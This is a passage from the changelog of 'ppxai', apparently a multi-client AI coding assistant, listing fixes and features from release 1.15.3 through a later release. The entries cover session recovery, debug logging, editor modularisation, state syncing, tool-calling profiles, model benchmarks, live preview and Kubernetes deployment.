  issue exposed during testing: emit passed `sender=self` as a
  kwarg but lambdas expected it positionally, spamming TypeError.
  Fixed to pass positionally.
- **Textual TUI `_check_session_restoration` — undefined
  `status_bar`.** NameError in the restore-branch of
  `tui/app.py::_check_session_restoration`; swapped to
  `self._status_bar`.
- **Session recovery prompt ordering** — moved
  `check_session_recovery()` to run BEFORE provider/model selection
  in `ppxai/rich/main.py`, so a Ctrl+C during selection no longer
  silently skips the prompt. Debug logging added inside the
  recovery function so future regressions leave evidence in
  `tui-debug.log`.
- **Session state — disk-scan fallback.** When
  `~/.ppxai/session-state.json` is missing but saved sessions
  still exist, engine scans `~/.ppxai/sessions/` for the newest
  session (flat or directory format), returns a synthesized state
  with `"recovered_from_disk": true`. Every client picks this up
  for free: Rich, Textual, web (`/sessions/last` + `/sessions/restore`),
  VSCode. Prompt wording in each client distinguishes "state pointer
  missing" from normal auto-restore.
- **Debug-log state persistence.** `/debug-log on` / `/debug-log off`
  now writes `tui.debug_log` to `ppxai-config.json` and is restored
  in `config.initialize()` BEFORE any client code runs. Sets
  `PPXAI_DEBUG=1` environment variable so Loggers created later
  (engine, chat, server) pick it up too. Every client gets
  persistence for free: Rich `/debug-log`, Textual `toggle_debug_logging`,
  Web/VSCode `POST /config/debug-log`. New `docs/debug-logging.md`
  explains the flow.
- **AppState `debug_log` synced from config on startup.**
  `EngineClient.__init__` now calls `get_debug_log_enabled()` and
  `state.set("debug_log", ...)` to match — previously the server's
  file logger was enabled but AppState stayed at default False, so
  the web UI's debug toggle incorrectly showed OFF.
- **read_file** — added `offset` parameter and metadata header
  (`[File: path | N lines total | showing lines X-Y]`) so models
  handle large files without re-reading from the top.

### Deploy (K8s / coder)

- **Dockerfile** — added `[data]` pip extras (pypdf, openpyxl, python-pptx, pdf2image) + `poppler-utils` + `libreoffice-nogui` system packages
- **Data persistence** — `PPXAI_DATA_DIR` moved from ephemeral `/tmp/session` to persistent `/workspace/.ppxai` (workspace PVC with Retain policy)
- **PV affinity** — `SessionMeta.workspace_pv` persists PV name so PVC recreation binds to the correct volume (prevents data loss during namespace churn)
- **deploy.sh resilience** — pre-creates namespace with Helm labels, auto-recovers Reflector-synced secrets (LDAP, TLS) via annotation toggle, auto-creates API key secret from vllm namespace
- **Ingress** — `proxy-body-size: 50m` for file uploads through nginx
- **Login wait** — polling increased from 10s to 60s with progress messages for cold pod starts
- **VL sidecar** — `tools.vision_model` configured for Qwen3-VL-8B-Instruct (auto-caption images on text-only models)

## [1.17.3] - 2026-04-03

### Added

- **CodeMirror modular architecture** — replaced 5 monolithic bundles (6.3MB, each bundling full CM core) with shared `core.min.js` (411KB, loaded once) + 30 per-language addons; lazy-loaded on first use
- **30 editor languages** — native: Python, JavaScript, JSON, YAML, Markdown, HTML, CSS, SQL, Rust, Go, Java, C/C++, XML, PHP; legacy modes: Shell, TOML, Dockerfile, Ruby, Perl, Lua, Swift, R, Kotlin, Scala, PowerShell, Diff, Protobuf, Nginx, CMake, Properties
- **Verbose Tools toggle** — menu indicator in web app `⋮` menu with green-dot active state; SSE `state_sync` push for `tools_verbose` and `debug_log` fields
- **Benchmark K8s jobs** — `--agents-md` toggle, delta test results, in-cluster benchmark runs
- **New models benchmarked** — Qwen3.5-122B-A10B-NVFP4, Qwen3.5-27B-FP8, Qwen3-Coder-Next-NVFP4-GB10

### Fixed

- **DataFileView and MarkdownFileView** — updated to new modular `cm6.newEditor()` API with language parameter; edit mode now gets proper syntax highlighting for JSON, YAML, TOML, Markdown
- **CodeMirror per-language cache** — each language addon self-registers into `cm6.langs`; switching between files in different languages preserves correct syntax highlighting
- **Filename-based language detection** — `Makefile` → shell, `Dockerfile` → dockerfile, `CMakeLists.txt` → cmake
- **Heartbeat stream abort** — skip health failure counting while `isStreaming` is true (single-worker uvicorn can't serve `/health` during LLM streaming)
- **Helm ingress** — skip ingress on upgrade, re-add rule on existing session login, field manager conflict fix, raw REST API for server-side apply
- **Preview relative URLs** — poll and asset paths use relative URLs for K8s ingress compatibility

### Changed

- **TODO consolidation** — 11 files → 2 active (`TODO-appstate-codegen.md`, `TODO-routing.md`) + 4 archived; all open items retargeted to v1.18.x
- **ROADMAP** — added v1.17.0/v1.17.1/v1.17.2 completed sections, v1.18.x planned section
- **Tool failure hints** — improved AGENTS.md hints for tool calling reliability

## [1.17.2] - 2026-03-27

**Focus:** AppState alignment across all 5 clients, thread-safety, SSE state sync, iTerm2 image rendering

### Added

- **SSE state_sync push** — engine pushes `STATE_SYNC` events via SSE side-channel when key AppState fields change (provider, model, tools, agent_mode, working_dir, session_name); web app and VSCode extension update local state automatically
- **Event router pattern** — `EventHandler` and `TUIEventHandler` use strategy dispatch dicts for O(1) event lookup instead of if/elif chains

### Fixed

- **AppState thread-safety** — listeners dispatch outside the lock (was inside RLock); event queue protected by threading.Lock with `enqueue_event()`/`drain_events()` API; fixes race between SSE drain loop and AppState observers
- **Rich TUI AppState alignment** — `get_status_line()` reads all state through AppState; `restore_session_to_handler()` relies on atomic AppState update; `agent_mode` reads from state consistently across Rich and Textual TUI
- **HTTP server AppState alignment** — `GET /status` returns `state.snapshot()`; all provider/model/tools reads in routes use `state.get()`; `ServerCommandContext` reads from `engine.state`
- **ppxaide iTerm2 image rendering** — was incorrectly assigned Kitty Graphics Protocol (TGP); now uses native iTerm2 inline image protocol (OSC 1337) via `ITerm2ImageWidget`
- **ppxaide image display without PIL** — `ITerm2ImageWidget` reads PNG/JPEG/GIF dimensions from file headers via `struct` when Pillow isn't installed; `ImageHandlerFactory` accepts native widget without `textual-image` dependency
- **ppxaide file tree sync** — AppState `working_dir` observer now updates file tree widget; `/cd`, session restore, and engine tool changes all propagate to the file browser
- **Preview `--serve` venv detection** — auto-detect checks `venv/bin/python` and `.venv/bin/python` before falling back to bare `python3`
- **Preview single-quoted commands** — `/preview --serve 'python main.py'` now works alongside double-quoted syntax

### Changed

- **All 17 AppState fields wired** — session usage (tokens, cost, context%) synced via `session.on_usage_updated` callback; session_name via `on_name_changed`; debug_log via Textual toggle
- **Event queue renamed** — `_consent_event_queue` → `_event_queue` with thread-safe `enqueue_event()`/`drain_events()` API
- Removed 16 unused imports across engine, Rich TUI, and Textual TUI modules

## [1.17.1] - 2026-03-23

**Focus:** AppState convergence, web terminal, preview hardening, server dependency injection, client.py decomposition

### Added

- **AppState** (`ppxai/engine/app_state.py`) — canonical observable application state with `subscribe()`/`notify()` pattern; wired into EngineClient, CommandHandler, Textual TUI, Web app, and VSCode extension; 243 unit tests
- **Web terminal** — interactive xterm.js terminal with PTY WebSocket backend; `/terminal`, `/term`, `/sh` commands in web and VSCode clients
- **Preview `--serve` flag** — full-stack preview launches backend process alongside frontend; `ppxai-desktop` serves previews with live backend
- **Preview `--proxy` flag** — K8s full-stack preview via reverse proxy through ingress path prefix
- **Preview K8s ingress detection** — automatic reverse proxy path prefix for K8s ingress compatibility
- **80 new tests** — ops modules (`session_ops`, `provider_ops`, `tool_ops`, `context_ops`) and server routes; graph-analysis-driven coverage

### Fixed

- **Preview route collision** — previewing files in `static/` directories no longer collides with the static file mount
- **Preview absolute URLs** — poll and asset paths in subdirectories now use absolute URLs instead of broken relative ones
- **Preview helpful 404** — previewed HTML making API calls to the preview server now gets an actionable error instead of silent failure
- **Preview python→python3** — macOS compatibility fix; backend stderr surfaced on failure
- **SSE keepalive** — reduced from 15s to 5s to prevent false disconnect detection in browsers
- **Consent route crash** — undefined `x_session_id` variable in consent route handler
- **Sessions route** — variable collision in `get_sessions` route
- **Web preview iframe** — URL encoding and sandbox warning fixes
- **Terminal WebSocket 403** — event loop fd reader for PTY output; HTTP middleware now skips WebSocket upgrades
- **Lazy imports** — 3 + 2 remaining lazy imports moved to module level (DAG compliance)
- **Swallowed exceptions** — logging added to 8 previously silent exception handlers

### Changed

- **`client.py` decomposition** — monolith split into ops modules: `session_ops.py`, `provider_ops.py`, `tool_ops.py`, `context_ops.py`; client.py reduced to facade
- **FastAPI dependency injection** — session resolution extracted from route handlers into FastAPI `Depends()` dependencies
- **`reload_config` consolidation** — scattered reload calls consolidated into `get_or_create_session`
- **`stream_handler.py` extraction** — stream handling logic extracted from Textual `app.py`
- **`constants.Default` centralization** — magic numbers (keepalive interval, debounce delay, max retries, etc.) moved to `constants.Default` enum
- **`CommandContext.__getattr__` proxy** — adapter boilerplate in command handlers replaced with attribute proxy
- **Web command help** — updated for `/terminal`, `/preview --serve`/`--proxy`, `/config` commands

## [1.17.0] - 2026-03-19

**Focus:** Server/config modularization, K8s deployment POC, key bindings registry, Textual 8.1.1, import DAG cleanup

### Added

- **Server modularization** — `http.py` (2,936 lines) split into 13 route modules under `server/routes/` + shared `state.py`, `models.py`, `streaming.py`; facade reduced to 372 lines
- **Config modularization** — `config/__init__.py` (943 lines) split into `providers.py`, `tools.py`, `features.py`, `paths.py`, `prompts.py`, `context.py`; hub reduced to 262 lines
- **K8s deployment POC** (phases 1-5) — namespace, StorageClasses, in-cluster registry, Kaniko builds, session manager (FastAPI + k8s SDK), login service, LDAP auth, Helm chart
- **Key bindings registry** (`ppxai/tui/keys.py`) — single source of truth for all 32 keyboard shortcuts; widget BINDINGS generated via `get_widget_bindings()`; `/keys` and `/keys conflicts` commands
- **Protocol-based dependency inversion** — `ToolEngineProtocol` and `ToolManagerProtocol` in `engine/types.py`; all 9 tool modules use direct protocol imports instead of TYPE_CHECKING
- **Client log forwarding** — server-side log forwarding from web/VSCode clients
- **Web heartbeat watchdog** — stale connection detection
- **Benchmark: qwen2.5-coder-7b** — LM Studio eval (69.4% / 72.2% with AGENTS.md); multi-model routing plan
- **Shared deploy configs** — `deploy/shared/` with AGENTS.md and ppxai-config for k8s deployments
- **AppState architecture docs** — 6-part TODO series for cross-client state management

### Fixed

- **Web streaming layout thrashing** — RAF-based rendering prevents layout recalculation storms
- **Preview panel freeze on display_file** — concurrent file display requests handled properly
- **Preview URLs for reverse proxy** — all URLs now relative (works behind ingress path prefix)
- **Stale session detection** — verifies pod exists before returning "existing"
- **Tool fixes** — container.py and display.py error handling improvements

### Changed

- **Textual 8.1.1** — upgraded from 7.4.0 (DirectoryTree threading fixes, weak-ref DOM, GC improvements)
- **Lazy import cleanup** — ~70 imports moved to top-level across 30+ files; all 14 TYPE_CHECKING blocks eliminated
- **install.ps1** — Windows installer rewritten
- **VSCode extension** — chatPanel and httpClient improvements
- **display-only ctrl+enter** — replaced empty action string hack with explicit `action_noop()`

## [1.16.2] - 2026-03-07

**Focus:** Web app RightPanelFrame, file tree sidebar, inline images, web refactor, server fixes

### Added

- **Web app: RightPanelFrame** — view stack navigator with LRU eviction, dedup, back/forward navigation, pin, and position indicator; full Playwright coverage (34 tests)
- **Web app: view types** — `CodeEditorView` (unified view/edit with CodeMirror 6), `MarkdownFileView` (rendered/source/edit), `DataFileView` (table/tree for CSV/JSON/YAML/TOML/HCL), `ImageFileView` (click-to-zoom), `PdfFileView` (embedded iframe)
- **Web app: collapsible file tree sidebar** — VSCode-style browser; lazy-load via `/files/list`, drag-to-resize, left-click preview, right-click `@file` inject, `localStorage` state persistence; `..` parent entry at top, double-click dir to cd into it, right-click dir to cd here; `/files/list` response includes `at_fs_root` flag
- **Web app: inline image preview** — images in chat bubbles render inline; click to open lightbox zoom overlay
- **Web app refactor** — `ApiClient` for all fetch calls, `CommandDispatcher` (slash command routing), `StreamHandler` (proper buffer/RAF rendering), `AppState` (centralised state), virtual scroll (60-message window)

### Fixed

- **Web app: side panel saves to wrong path** — `/files/read` returned `path.name` (basename); now returns relative path from working dir; `app.js` prefers original `filepath` over `data.filename` in editor
- **Validator false positive on apology** — `_claims_success()` now returns `False` immediately when response contains apology phrases ("apologies", "you are right", "I missed", etc.)
- **Inline `<think>` block parsing** — Qwen3 via vLLM: inline thinking blocks now routed to `REASONING_CHUNK` events instead of leaking into response text
- **Three post-release bugs** — `Key.ctrl` binding removed (Textual deprecation), `initResizeHandle` null crash when sidebar element missing, stale file tree paths after working dir change
- **Stale session pointer** — last-session pointer now cleared if session file has been deleted
- **Absolute/home paths in file API** — `/files/list` and `/files/tree` accept absolute paths and `~`-prefixed paths
- **Default working dir** — engine working dir now initialised to `Path.home()` on session creation (fixes binary CWD being `/`)
- **Redundant `set_model` calls** — `/provider` switch no longer triggers 3–4 redundant `set_model` calls
- **File tree refresh storm** — `working_dir_changed` events debounced (300ms); session restore no longer triggers multiple `/files/list` calls
- **Validator false positive: success-after-retries** — `_check_success_after_failure` now only flags when the *most recent* tool call failed; earlier failures in a retry sequence no longer cause false `claim_contradicts_result` errors
- **Shell: configurable shell binary and login mode** — new `tools.shell.shell_bin` (e.g. `"/bin/zsh"`) and `tools.shell.login_shell` (bool) config keys; setting `login_shell: true` invokes the shell with `-l` so the full user environment (PATH, nvm, pyenv, etc.) is sourced, matching the user's interactive terminal
- **Inline image disappears after stream_end** — `stream_end` now appends inline image markdown to the server's text response rather than overwriting `fullContent`
- **Redundant display_file tool result bubble** — `showToolResult` now skips the bubble when `data.tool === 'display_file'`; image is already visible inline and non-image files open in RightPanelFrame
- **Stale expandedDirs after cd** — `FileTreeComponent.refresh(clearExpanded=true)` collapses old subpaths on working dir change, eliminating 404 storms and doubled path segments
- **File tree flickers on every chat send** — `working_dir_changed` debounce now skips refresh when path hasn't changed; session restore replays the same cwd causing needless `refresh(true)` calls
- **AI text inserted above inline image** — `stream_end` now renders inline images before the AI text response, matching the order shown during streaming

### Changed

- **Default models updated** — `ppxai-config.json`: sonar-pro (Perplexity), gemini-3-flash-preview (Gemini), gpt-4.1-mini (OpenAI default), gpt-5.1-codex-mini (OpenAI coding)
- **AGENTS.md** — Qwen3-4B model hints added; provider hints expanded for `local`, `dgx-vllm`, `openai`, `gemini`; global preferences reorganized

## [1.16.1] - 2026-03-01

**Focus:** FileTree browser, CommandFactory server pattern, unified session restore, pre-release tech debt

### Added

- **FileTree widget** (`ppxai/tui/widgets/file_tree.py`) — Norton Commander-style file browser in ppxaide; `Ctrl+B` toggle, `Enter` preview, `Ctrl+Enter` edit, `Space` injects `@file:path` into chat input; 28 unit tests
- **CommandFactory server pattern** — `POST /command` HTTP endpoint routes to same `CommandFactory` used by TUI/CLI; `/usage` unified across TUI, VSCode, and Web clients
- **`EngineClient.restore_session()`** — single authoritative session restore covering provider, model, tools, and working_dir; fixes JSON-RPC client never restoring provider/model

### Fixed

- `TypeError: 'bool' object is not iterable` in Codex Responses API (`_non_stream_responses` iterated `item.content` which can be `True`)
- SSE exception handlers now log full traceback unconditionally; `sse_coding_task_generator` had no exception logging at all
- Pre-flight `validate_and_fix_alternation()` before provider call — prevents recurring 400 errors from Perplexity and other strict providers on malformed session history
- `ppxai-server` binary crash on startup (`prompt_toolkit` was incorrectly excluded from PyInstaller spec)
- Side panel silently discarded unsaved edits on close — now prompts to save
- `Ctrl+Enter` in FileTree blocked by app-level priority submit binding
- Duplicate provider/model switch log entries
- `STREAM_START` event missing in some `chat_simple` code paths
- `GeminiProvider` deprecated `thinking_budget` → `thinking_level`

### Changed

- Lazy imports eliminated from `engine/context.py`, `engine/session.py`, `server/http.py`, `server/jsonrpc.py`, and Rich TUI client modules (DAG-style imports throughout)
- 6 regex patterns replaced with more robust alternatives: filename detection handles dotfiles + multi-dot names; markdown link parser uses bracket/paren depth counting; success-claim detection uses keyword set + proximity window; tool JSON detection uses `_find_json_objects()`; Rich markup stripping preserves citation markers `[1]`/`[2]`; inline formatter uses linear pass (code > bold > italic priority)
- `RichRenderer` gains `ConsentResult` and `PromptResult` renderers (were silently missing)

## [1.16.0] - 2026-02-26

**Focus:** Profile-driven tool loop, multi-tool support, agent UI improvements, benchmark v2

This release rewrites the core tool calling loop in `chat.py` with profile-driven routing,
proper `tool` role messages, multi-tool support, and grouped tool call UI across all 4 clients.
154 files changed, 30,400+ lines added. 1,536 tests passing.

### Added - Provider Hierarchy (Step 1)

- **`BaseProvider` ABC** — all providers inherit shared interface; `hasattr` guards eliminated
- **`get_capabilities_for_model()`** — guaranteed method on all providers
- **61 provider hierarchy tests** (`test_provider_hierarchy.py`)

### Added - Profile-Driven Tool Loop (Step 2)

- **Profile-driven mode routing** — `ToolCallingProfile.mode` ("native", "prompt_based", "auto") replaces binary `native_tool_calling` decision; provider capabilities gate native mode
- **Fallback on empty/failure** — configurable retry with prompt-based messages when native returns empty or unknown tool
- **Belt-and-suspenders** — models with fallback flags get tool descriptions injected into system prompt even in native mode
- **Truncation recovery** — raw JSON truncation detection, escalating recovery messages, `MAX_TRUNCATION_RETRIES=3` cap with `stuck_tool_loop` WARNING event
- **27 profile routing + truncation tests** (`test_chat_profile_routing.py`, `test_engine_tool_parsing.py`)

### Added - Proper Tool Messages (Step 3)

- **Native `tool` role messages** — `assistant` (with `tool_calls` field) + `tool` role result messages replace synthetic assistant/user pairs
- **`Message` type extended** — `tool_calls` and `tool_call_id` fields on `Message` dataclass
- **All 4 providers updated** — `_convert_messages()` handles `tool` role in base, openai_native, openai_compat, gemini
- **Session serialization** — save/load handles new fields; v1.15.x sessions load via `None`-safe `.get()`
- **28 tool message tests** (`test_tool_messages.py`)

### Added - Multi-Tool Support (Step 4)

- **All native tool calls processed** — `for tc in tool_calls_list` replaces `native_tool_calls[0]`
- **`parallel_tool_calls` gating** — profile flag controls whether all or only first tool call is processed
- **Sequential execution** — per-tool consent and loop detection for each call in a batch

### Added - Agent UI Noise Reduction (Step 5)

- **`TOOL_GROUP_START`/`TOOL_GROUP_END` events** — engine wraps each iteration's tool calls for client-side grouping
- **`AGENT_COMPLETE` event** — emitted after tool loop with iteration count and commit hash
- **Web app** — collapsible `.tool-group` containers, checkpoint bubble suppression, undo badge only on commits
- **VSCode extension** — tool group forwarding and CSS styling
- **ppxaide TUI** — non-verbose summary mode (one line per group); verbose mode unchanged
- **ppxai Rich CLI** — dim separator lines with iteration number and status
- **SSE event type dispatch fix** — side-channel events emit correct EventType (was all `consent_request`)
- **Consent deadlock fix** — SSE generator uses racing poll pattern instead of `async for`

### Added - Config Integration (Step 6)

- **Per-model `tool_calling` overrides** — 3-layer precedence: built-in profile → AGENTS.md → ppxai-config.json
- **AGENTS.md `tool_calling` YAML section** — glob-pattern matching for model-specific tool calling config
- **`/model info` command** — shows effective profile with source attribution per field
- **16 config + bootstrap + profile merging tests**

### Added - Benchmark v2 (Step 7)

- **36 tests across 9 categories** — hallucination_resistance, tool_calling, code_editing, format_compliance, instruction_following, reasoning, error_recovery, agentic_tool_loops, efficiency
- **8 new agentic tests** — `patch_apply_verify`, `search_then_edit`, `fix_verify`, `information_gathering`, `error_recovery_chain`, `multi_file_review`, `claim_without_action`, `consecutive_tool_loop`
- **Efficiency metrics** — `time_to_first_tool_call`, `tool_call_efficiency` scoring by redundant calls
- **Partial credit scoring** — `score` field (0.0-1.0) with per-test weighting
- **`_dedup_tool_call()` helper** — returns feedback for duplicate tool+args in multi-turn tests
- **AGENTS.md delta testing** — `--agents-md both` mode runs suite twice and reports per-category delta
- **Token/tool call tracking** — `total_tokens`, `total_tool_calls` in `BenchmarkResult.metadata`
- **29 models ranked** across 100+ benchmark runs

### Added - Commands

- **`/ls` command** — directory listing in all 3 clients (ppxaide TUI, Web, Rich CLI)
- **`/tree` command** — directory tree in all 3 clients
- **`GET /files/list`** and **`GET /files/tree`** HTTP endpoints for IDE integration

### Added - Session Management

- **Session context reset on model switch** — `session.reset_for_model_switch()`
- **Per-model iteration limits** — `ModelProfile.max_tool_iterations` field consulted by `chat.py`
- **Session pollution detection** — bigram similarity >90% triggers WARNING after iteration 1
- **SSE disconnect detection** — `request.is_disconnected()` in `sse_event_generator`

### Changed

- **Sonar model profiles** — all sonar profiles changed to `mode="prompt_based"` (matching Perplexity API capabilities)
- **Sonar/Perplexity AGENTS.md hints** — rewritten for prompt-based tool calling
- **Gemini 3.1 model profiles** — tier S→A, `max_tool_iterations` 25→20, `strip_json_from_text=True`
- **Default models** — optimized for cost and new-user experience
- **`contradiction_detection` test** — check acknowledgment patterns before contradictions (fixes negation false positives)

### Fixed

- **Tool usage tracking** — accumulated usage now includes tool call costs in final STREAM_END metadata
- **Provider pricing** — corrected pricing across all provider configs
- **ppxaide binary** — fixed missing tree-sitter syntax highlighting in PyInstaller build
- **Usage report** — fixed missing prompt/completion token breakdown

---

## [1.15.6] - 2026-02-19

### Added - Native OpenAI Provider

- **`OpenAINativeProvider`** (`ppxai/engine/providers/openai_native.py`) — Standalone provider for OpenAI API
  - Chat Completions API for GPT-4.1, GPT-5.x, o-series models
  - Responses API for Codex and Pro models (gpt-5.1-codex, gpt-5.2-pro)
  - Automatic `max_completion_tokens` handling for GPT-5.x and o-series
  - Restricted generation param stripping (temperature, top_p rejected by newer models)
  - Reasoning token extraction for o-series models
  - Native function calling with streaming tool call assembly
  - 404 auto-fallback: Chat Completions → Responses API when model isn't a chat model
  - Web search via `web_search_preview` tool (Responses API, opt-in)
- **46 unit tests** for native OpenAI provider (model classification, message conversion, streaming, error handling, prompt-based routing)
- **AGENTS.md hints** for OpenAI provider and model-specific hints (gpt-5.2, gpt-5, gpt-4.1, o4-mini, codex)

### Added - Model Profile System (Foundation for v1.16.0)

- **`model_profiles.py`** (`ppxai/engine/model_profiles.py`) — `ToolCallingProfile` and `ModelProfile` dataclasses encoding per-model tool calling strategy, API routing, max_tokens, and benchmark tier
- **`ModelProfileRegistry`** — Glob-pattern matching registry (case-insensitive, first match wins)
- **37 built-in profiles** covering all benchmarked models: OpenAI (14), Perplexity (5), Gemini (5), DGX/vLLM Qwen3 (5), Ollama Qwen (3), GPT-OSS (1), legacy GPT-4o (2), reasoning o-series (5)
- **`get_model_profile()`** method added to `BaseProvider`, `OpenAINativeProvider`, and `GeminiProvider` (scaffolding for v1.16.0 profile-driven tool loop)
- **41 model profile tests** — profile matching, glob patterns, shadowing prevention, tier validation, data integrity

### Added - Tool Call Parser Improvements

- **Brace-counting JSON parser** (`_find_json_objects()`) — Replaces regex-based extraction; correctly handles nested braces in `apply_patch` diffs containing code with `{` and `}` characters
- **`strip_tool_json_from_text()`** — Strips duplicate tool call JSON from response text when native `tool_calls` are present (Gap 4: tool_json_in_content anti-pattern), also strips surrounding markdown code fences
- **`detect_truncated_tool_call()`** — Detects "I'll use X tool" + incomplete JSON patterns for targeted retry feedback

### Added - Benchmark System Improvements

- **Benchmark results** for 27 model variants (54+ runs across 7 categories, 26 tests each)
- **Model behavior analysis** (`docs/model-behavior-analysis.md`) — 5 behavior tiers (S/A/B/C/D), per-category scores, 5 architectural gap findings
- **`--tool-calling-method`** CLI flag — Force `native`, `prompt_based`, or `auto` mode per benchmark run
- **`--debug`** flag — Saves per-request JSON to `debug/` with full AI response content, tool_calls, and errors
- **Profile-aware benchmark runner** — Consults `ModelProfile` for native vs prompt-based routing
- **Engine bypass** — Benchmark runner calls provider directly, avoiding engine tool conflicts
- **Prompt-based scoring fix** — `tool_json_in_content` penalty removed for prompt-based mode (expected behavior)

### Added - Packaging

- **Windows ZIP packager** (`scripts/package-windows-zip.ps1`) — Creates offline deployment ZIP with binaries + web UI for air-gapped environments

### Added - Response Validation & Debug Improvements

- **Read-claim validator** (`_check_read_claims_without_tools()` in `validator.py`) — Detects "I read each file" / "reviewed all files" claims when 0 `read_file` tool calls were made; 6 regex patterns + 5 tests
- **Truncation retry `[SYSTEM: ...]` framing** — Retry messages now use system framing instead of conversational text to prevent models from misinterpreting retries as conversation

### Changed

- **OpenAI provider registration** — `openai` provider now uses `OpenAINativeProvider` instead of `OpenAICompatibleProvider`; openrouter, local, custom providers unchanged
- **`PROMPT_BASED_MODEL_PREFIXES`** — Renamed from `PROMPT_BASED_MODELS`, changed from exact match (`in`) to prefix match (`.startswith()`) so dated model IDs like `o4-mini-2025-04-16` get correct prompt-based routing
- **Benchmark engine runner** — Loads AGENTS.md hints from all scopes (global, project, subdir) matching real client behavior
- **Retired Gemini 2.0 Flash models** — Removed from default config (expired preview models)
- **gpt-5-nano max_tokens** — Increased from 2048 to 8192 to prevent empty synthesis after tool iterations
- **codex-mini tuning** — Profile: added `strip_json_from_text`, `fallback_on_empty`, `restricted_params`, tier C→B; AGENTS.md: anti-hesitation hint; config: `max_tokens: 16384`
- **gemini-3-pro tier** — Changed S→A (best benchmark 73.1%, below S threshold of 80%)

### Fixed

- **AGENTS.md hints for native providers** — Bootstrap/AGENTS.md hints were only injected for prompt-based mode; now injected for ALL providers (P1)
- **`bootstrap_prompt` NameError** in benchmark debug logging — Variable was never defined in scope; replaced with `system_content`
- **ppxaide `/debug-log on`** — Was toggling in-memory flags only; now calls `Logger.enable_all()` / `Logger.disable_all()` to actually enable file logging
- **Codex native tool calling** — Removed `_is_responses_api_model()` from prompt-based override; added belt-and-suspenders tool hint injection for Responses API models

### Documentation

- **v1.15.6/v1.16.0 release plan** (`docs/archive/RELEASE-PLAN-v1.15.6-v1.16.0.md`) — Phased release strategy, P0-P4 backlog, v1.16.0 breaking changes roadmap
- **Debug session archive** (`docs/archive/ARCHIVE-v1.15.6-debug-sessions.md`) — 5 debug sessions, 23 items (A0-A14, C1-C9), key discoveries
- **DGX Spark setup guide** — Sanitized, removed sensitive info and Ollama references

---

## [1.15.5] - 2026-02-15

### Changed - Multi-Line Chat Input (Breaking UX Change)

- **Multi-line input in ppxaide** - Input box now uses TextArea widget instead of single-line Input
  - **Enter** inserts a newline (allows multi-line messages, code blocks, etc.)
  - **Ctrl+Enter** submits the message (shown in footer for discoverability)
  - Auto-expands from 1 line up to 18 lines as content grows, then shows scrollbar
  - All existing functionality preserved: command history (Up/Down), tab completion, focus management
  - Design rationale: Shift+Enter was tried first but many terminals cannot distinguish it from Enter

### Fixed - Escape Key Handling

- **Escape key properly dismisses UI elements** - Priority-based dismissal: help panel > modal screens > side panel
  - `action_cancel()` rewritten with clean priority chain
  - `on_key()` used instead of `_on_key()` in ChatTextArea — allows Escape to bubble up to app-level handlers
  - `q` key binding added to close help panel (common convention)
  - Command palette re-enabled (was temporarily disabled during debugging)

### Fixed - Build

- **PyInstaller `blinker` hiddenimport** - Added `blinker` to `ppxaide.spec` to fix `ModuleNotFoundError` when running ppxaide binary (required by EventBus)

### Changed - Benchmarks

- **`tool_calling_method` metadata** - Benchmark results now record whether native or prompt-based tool calling was used
- **Comprehensive BENCHMARKS.md guide** - 700+ line guide covering all 7 test categories (28 tests), scoring, analysis tools
- **Legacy benchmark files archived** - 15 old JSON files moved to `benchmarks/llm-eval/docs/archive/legacy/`

### Housekeeping

- **Removed 7 debug notifications** from `action_cancel()` that were added during Escape key development
- **15 new multi-line input tests** - ChatTextArea, Ctrl+Enter binding, submit handler, history preservation
- **`native_tool_calling: true`** added to OpenAI/OpenRouter in example config
- **`RELATED-PROJECTS.md`** added documenting ppxai ↔ ppxai-sre relationship
- **TODO-v1.15.3.md** marked as complete

---

## [1.15.4] - 2026-02-13

### Added - Live HTML Preview (`/preview` command)

- **`/preview` command** - Live-reloading HTML preview across all 3 clients
  - **TUI**: Stdlib `PreviewServer` (http.server + threading), auto-opens browser
  - **Web App**: Iframe with `/preview/{filepath}` endpoint, split panel UI
  - **VSCode**: `WebviewPanel` with `FileSystemWatcher` for live reload
- **`PreviewServer`** (`ppxai/preview_server.py`) - Standalone HTTP server with mtime polling at `/poll`
- **`rewrite_asset_paths()`** - Cache-buster support appending `?_t=<mtime>` for reliable CSS/JS/JSON live-reload
- **`inject_reload_script()`** - Auto-injects polling JavaScript into preview HTML
- **`resolve_preview_path()`** - Resolves preview file paths with security validation
- **FastAPI endpoints** - `/preview/poll/{path}`, `/preview/static/{path}`, `/preview/{path}` with session-scoped working directory
- **Non-HTML asset serving** - Preview iframe `fetch()` for JSON/CSS/JS files now served correctly via `FileResponse`
- **Session resolution from Referer** - JS `fetch()` calls from preview iframe resolve session from Referer header

### Added - VSCode Extension Improvements

- **Consent EventBus migration** - Consent dialog handling moved to EventBus pattern
- **Preview auto-refresh** - `FileSystemWatcher` monitors CSS/JS/JSON/SVG/PNG/JPG siblings for live reload
- **Autocomplete fixes** - Improved slash command autocomplete reliability
- **highlight.js rebuild** - Added PowerShell, Dockerfile, DOS, AppleScript language support

### Fixed - Web Tools & SSL

- **Corporate SSL support** - New `_create_ssl_context()` respects `SSL_VERIFY` and `SSL_CERT_FILE` env vars
- **`get_weather` HTTP fallback** - Tries HTTPS first, falls back to HTTP when corporate proxy stalls HTTPS
- **Configurable web tool timeouts** - `tools.<name>.timeout` in ppxai-config.json (default 15s)

### Fixed - Debug Logging

- **`/debug-log on` enables ALL logger instances** - Previously only enabled "tui" logger
- **`Logger.enable_all()` / `Logger.disable_all()`** - Class methods for centralized log control across all components

### Fixed - Session & Provider

- **Session restore** - Correctly restores provider/model from session metadata
- **Gemini provider** - Fixed content handling for tool responses with None content

### Added - Benchmarks & Testing

- **Qwen3-Coder-Next FP8 benchmarks** - 3 benchmark runs with per-category analysis
- **Model evaluation summary** - Comparative table across 7 tested models
- **34 new preview tests** - Covering utilities, server, cache-busting, and data file serving
- **16 new SSL tests** - Corporate proxy, timeout, and fallback scenarios
- **Total tests: 1,227 passing**

### Documentation

- **RELEASE-NOTES-v1.15.4.md** - Complete release documentation
- **archive/v1.15.4/PLAN-live-html-preview.md** - Implementation plan for preview feature
- **archive/v1.15.4/BUGFIX-WEB-TOOLS-CORPORATE-SSL.md** - Updated from planned to fixed status

---

## [1.15.3] - 2026-02-07

### Fixed - Config Hot-Reload & DAG-Based Initialization

- **Config hot-reload** - `/model` and `/provider` commands now auto-reload config from disk
  - All 3 clients (TUI, Rich, HTTP server) reload config before restoring sessions
  - HTTP + JSON-RPC endpoints reload before listing/switching providers/models
  - Fixes stale config cache when config file is edited externally
  - Root cause: ConfigStore singleton + EngineClient snapshot pattern caused stale references
